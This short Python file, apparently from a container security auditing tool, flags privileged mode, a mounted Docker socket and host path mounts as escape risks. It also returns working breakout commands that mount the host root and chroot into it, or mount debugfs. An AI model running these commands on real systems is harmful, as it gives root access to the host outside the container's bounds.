from utils.logger import log_info, log_error, log_warning

class ContainerEscape:
    def __init__(self, env_data):
        self.env_data = env_data

    def check_indicators(self):
        log_info("Checking for container escape indicators")
        indicators = []
        if self.env_data.get('privileged'):
            indicators.append("Privileged mode detected - High risk of escape")
        if self.env_data.get('docker_sock'):
            indicators.append("Docker socket mounted - Potential for container breakout")
        if self.env_data.get('host_path_mount'):
            indicators.append("Host path mount detected - Filesystem escape possible")
        return indicators

    def generate_escape_poc(self, method="docker_sock"):
        if method == "docker_sock":
            return "docker run -it -v /:/host/ alpine:latest chroot /host/"
        return "mount -t debugfs nodev /mnt"
